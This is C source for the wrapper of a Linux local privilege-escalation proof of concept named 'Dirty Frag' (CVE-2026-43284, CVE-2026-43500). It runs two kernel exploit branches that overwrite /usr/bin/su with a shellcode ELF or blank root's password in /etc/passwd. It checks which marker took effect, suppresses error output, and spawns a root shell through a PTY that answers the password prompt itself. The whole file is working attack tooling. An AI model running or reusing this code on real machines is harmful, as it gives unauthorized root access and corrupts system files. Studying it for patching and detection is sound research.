/*
 * Dirty Frag top-level research wrapper.
 *
 * This file coordinates the two PoC branches, checks the branch-specific
 * marker states, and owns the shared PTY bridge after a marker is observed.
 * Branch implementations retain their standalone entry points, but the wrapper
 * invokes them in marker-only mode so final handling remains centralized.
 */
#define _GNU_SOURCE
#include "dirtyfrag.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <poll.h>
#include <signal.h>
#include <termios.h>
#include <sys/ioctl.h>
#include <sys/wait.h>
#include <sys/types.h>
#include <stdint.h>

/*
 * The 8 bytes our su payload places at file offset 0x78 — the first
 * instructions of the embedded shell ELF.  Sequence:
 *   31 ff   xor edi, edi
 *   31 f6   xor esi, esi
 *   31 c0   xor eax, eax
 *   b0 6a   mov al, 0x6a   (setgid)
 * Distros' original /usr/bin/su has different bytes here, so this is
 * a reliable post-patch marker.
 *
 * (We don't check offset 0 because /usr/bin/su already has the ELF
 * magic there — both before and after we patch.)
 */
static const uint8_t su_marker[8] = {
	0x31, 0xff, 0x31, 0xf6, 0x31, 0xc0, 0xb0, 0x6a,
};

static int su_already_patched(void)
{
	int fd = open("/usr/bin/su", O_RDONLY);
	if (fd < 0)
		return 0;
	uint8_t got[8];
	ssize_t n = pread(fd, got, sizeof(got), 0x78);
	close(fd);
	if (n != sizeof(got))
		return 0;
	return memcmp(got, su_marker, sizeof(su_marker)) == 0;
}

static int passwd_already_patched(void)
{
	int fd = open("/etc/passwd", O_RDONLY);
	if (fd < 0)
		return 0;
	char head[16];
	ssize_t n = pread(fd, head, sizeof(head), 0);
	close(fd);
	if (n < 9)
		return 0;
	return memcmp(head, "root::0:0", 9) == 0;
}

static int either_target_patched(void)
{
	return su_already_patched() || passwd_already_patched();
}

static void print_usage(const char *prog)
{
	printf("Usage: %s [options]\n", prog);
	printf("\n");
	printf("Dirty Frag research PoC wrapper for CVE-2026-43284 and CVE-2026-43500.\n");
	printf("Use only in isolated systems you own or are explicitly authorized to assess.\n");
	printf("\n");
	printf("Options:\n");
	printf("  -h, --help       Show this help text and exit.\n");
	printf("  -v, --verbose    Keep detailed branch output visible.\n");
	printf("  --force-esp      Select only the ESP/xfrm branch.\n");
	printf("  --force-rxrpc    Select only the RxRPC branch.\n");
	printf("\n");
	printf("Environment controls:\n");
	printf("  DIRTYFRAG_VERBOSE       Enable verbose mode.\n");
	printf("  DIRTYFRAG_CORRUPT_ONLY  Request marker-only mode in the RxRPC branch.\n");
	printf("  POC_TARGET_FILE         Override the RxRPC branch target path.\n");
	printf("  POC_UNSHARE             Request namespace setup in the RxRPC branch.\n");
	printf("  POC_NO_UNSHARE          Suppress namespace setup in the RxRPC branch.\n");
	printf("  LPE_MAX_ITERS           Cap fcrypt key-search iterations.\n");
	printf("  LPE_SEED                Set the fcrypt key-search seed.\n");
	printf("  LPE_AUTO_VERIFY         Enable non-interactive standalone verification.\n");
}

static void silence_stderr(int *saved_fd)
{
	*saved_fd = dup(STDERR_FILENO);
	int dn = open("/dev/null", O_WRONLY);
	if (dn >= 0) {
		dup2(dn, STDERR_FILENO);
		close(dn);
	}
}

static void restore_stderr(int saved_fd)
{
	if (saved_fd >= 0) {
		dup2(saved_fd, STDERR_FILENO);
		close(saved_fd);
	}
}

static char **append_corrupt_only(int argc, char **argv, int *new_argc)
{
	static char *flag = "--corrupt-only";
	static char *buf[64];
	int n = argc < 60 ? argc : 60;
	for (int i = 0; i < n; i++)
		buf[i] = argv[i];
	buf[n] = flag;
	buf[n + 1] = NULL;
	*new_argc = n + 1;
	return buf;
}

static void exec_su_login(void)
{
	const char *paths[] = {
		"/bin/su", "/usr/bin/su", "/sbin/su", "/usr/sbin/su", NULL,
	};
	for (int i = 0; paths[i]; i++)
		execl(paths[i], "su", "-", (char *)NULL);
	execlp("su", "su", "-", (char *)NULL);
}

static void write_best_effort(int fd, const void *buf, size_t len)
{
	ssize_t n = write(fd, buf, len);
	(void)n;
}

/*
 * Spawn `/usr/bin/su -` in a fresh PTY and bridge our tty to it.
 */
static int run_root_pty(void)
{
	int master = posix_openpt(O_RDWR | O_NOCTTY);
	if (master < 0)
		return -1;
	if (grantpt(master) < 0 || unlockpt(master) < 0) {
		close(master);
		return -1;
	}
	char *slave_name = ptsname(master);
	if (!slave_name) {
		close(master);
		return -1;
	}

	struct winsize ws;
	if (ioctl(STDIN_FILENO, TIOCGWINSZ, &ws) == 0)
		ioctl(master, TIOCSWINSZ, &ws);

	pid_t pid = fork();
	if (pid < 0) {
		close(master);
		return -1;
	}
	if (pid == 0) {
		setsid();
		int slave = open(slave_name, O_RDWR);
		if (slave < 0)
			_exit(127);
		ioctl(slave, TIOCSCTTY, 0);
		dup2(slave, 0);
		dup2(slave, 1);
		dup2(slave, 2);
		if (slave > 2)
			close(slave);
		close(master);
		exec_su_login();
		_exit(127);
	}

	signal(SIGTTOU, SIG_IGN);
	signal(SIGTTIN, SIG_IGN);
	signal(SIGPIPE, SIG_IGN);
	signal(SIGHUP,  SIG_IGN);
	(void)setpgid(0, 0);
	(void)tcsetpgrp(STDIN_FILENO, getpid());

	struct termios saved_termios;
	int restore_termios = 0;
	if (tcgetattr(STDIN_FILENO, &saved_termios) == 0) {
		struct termios raw = saved_termios;
		cfmakeraw(&raw);
		if (tcsetattr(STDIN_FILENO, TCSANOW, &raw) == 0)
			restore_termios = 1;
	}

	int auto_pw_sent = 0;
	int stdin_eof = 0;
	int saw_master_output = 0;
	int total_ms = 0;
	char buf[4096];

	for (;;) {
		struct pollfd pfds[2] = {
			{ stdin_eof ? -1 : STDIN_FILENO, POLLIN, 0 },
			{ master,                        POLLIN, 0 },
		};
		int pr = poll(pfds, 2, 200);
		if (pr < 0 && errno != EINTR)
			break;
		total_ms += 200;

		if (pfds[1].revents & POLLIN) {
			ssize_t n = read(master, buf, sizeof(buf));
			if (n <= 0)
				break;
			saw_master_output = 1;
			write_best_effort(STDOUT_FILENO, buf, n);
			if (!auto_pw_sent && n < (ssize_t)sizeof(buf)) {
				buf[n] = 0;
				if (strstr(buf, "Password") ||
						strstr(buf, "password")) {
					write_best_effort(master, "\n", 1);
					auto_pw_sent = 1;
				}
			}
		}
		if (!stdin_eof && (pfds[0].revents & POLLIN)) {
			ssize_t n = read(STDIN_FILENO, buf, sizeof(buf));
			if (n <= 0)
				stdin_eof = 1;
			else
				write_best_effort(master, buf, n);
		}
		if (pfds[1].revents & (POLLHUP | POLLERR))
			break;

		if (!auto_pw_sent && !saw_master_output && total_ms >= 1500) {
			write_best_effort(master, "\n", 1);
			auto_pw_sent = 1;
		}

		int status;
		pid_t w = waitpid(pid, &status, WNOHANG);
		if (w == pid) {
			for (int i = 0; i < 5; i++) {
				struct pollfd pf = { master, POLLIN, 0 };
				if (poll(&pf, 1, 50) <= 0)
					break;
				ssize_t n = read(master, buf, sizeof(buf));
				if (n <= 0)
					break;
				write_best_effort(STDOUT_FILENO, buf, n);
			}
			break;
		}
	}

	if (restore_termios)
		tcsetattr(STDIN_FILENO, TCSANOW, &saved_termios);
	close(master);
	return 0;
}

int main(int argc, char **argv)
{
	int verbose = (getenv("DIRTYFRAG_VERBOSE") != NULL);
	int force_esp = 0, force_rxrpc = 0;
	int saved_err = -1;
	int rc = 1;
	int new_argc;
	char **co_argv;

	for (int i = 1; i < argc; i++) {
		if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
			print_usage(argv[0]);
			return 0;
		} else if (!strcmp(argv[i], "--force-esp"))
			force_esp = 1;
		else if (!strcmp(argv[i], "--force-rxrpc"))
			force_rxrpc = 1;
		else if (!strcmp(argv[i], "-v") ||
				!strcmp(argv[i], "--verbose"))
			verbose = 1;
	}

	/* The PoC is meaningful only from an unprivileged starting point.
	 * If invoked as root, hand control to a normal shell instead of
	 * running either branch. */
	if (getuid() == 0) {
		execlp("/bin/bash", "bash", (char *)NULL);
		_exit(1);
	}

	/* Branch implementations support standalone behavior, but the chain
	 * wrapper owns the final PTY bridge.  Force branch calls to stop after
	 * their target-state stage so the wrapper can handle both paths
	 * uniformly. */
	co_argv = append_corrupt_only(argc, argv, &new_argc);

	if (!verbose)
		silence_stderr(&saved_err);

	/* Selection policy:
	 *   --force-rxrpc  -> RxRPC only, with a few retries because the
	 *                     fallback marker can depend on the key-search /
	 *                     trigger result.
	 *   --force-esp    -> ESP only.
	 *   default        -> ESP first, then RxRPC fallback if the ESP marker
	 *                     is not visible afterwards.
	 */
	if (force_rxrpc) {
		rc = dirtyfrag_rxrpc_branch_main(new_argc, co_argv);
		for (int i = 0; !passwd_already_patched() && i < 3; i++)
			rc = dirtyfrag_rxrpc_branch_main(new_argc, co_argv);
	} else if (force_esp) {
		rc = dirtyfrag_esp_branch_main(new_argc, co_argv);
	} else {
		rc = dirtyfrag_esp_branch_main(new_argc, co_argv);
		if (!su_already_patched()) {
			rc = dirtyfrag_rxrpc_branch_main(new_argc, co_argv);
			for (int i = 0; !passwd_already_patched() && i < 3; i++)
				rc = dirtyfrag_rxrpc_branch_main(new_argc, co_argv);
		}
	}

	int patched = either_target_patched();

	if (!verbose)
		restore_stderr(saved_err);

	if (patched) {
		(void)run_root_pty();
		return 0;
	}

	dprintf(2, "dirtyfrag: failed (rc=%d)\n", rc);
	return rc ? rc : 1;
}
